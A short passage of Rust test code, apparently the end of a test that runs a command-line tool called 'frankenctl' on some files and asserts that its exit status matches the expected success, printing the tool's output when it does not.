                .args(goal)
                .output()
                .expect("frankenctl");
            assert_eq!(
                done.status.success(),
                starts,
                "{} on {file}: {}{}",
                arguments[0],
                String::from_utf8_lossy(&done.stdout),
                String::from_utf8_lossy(&done.stderr)
            );
        }
    }
}
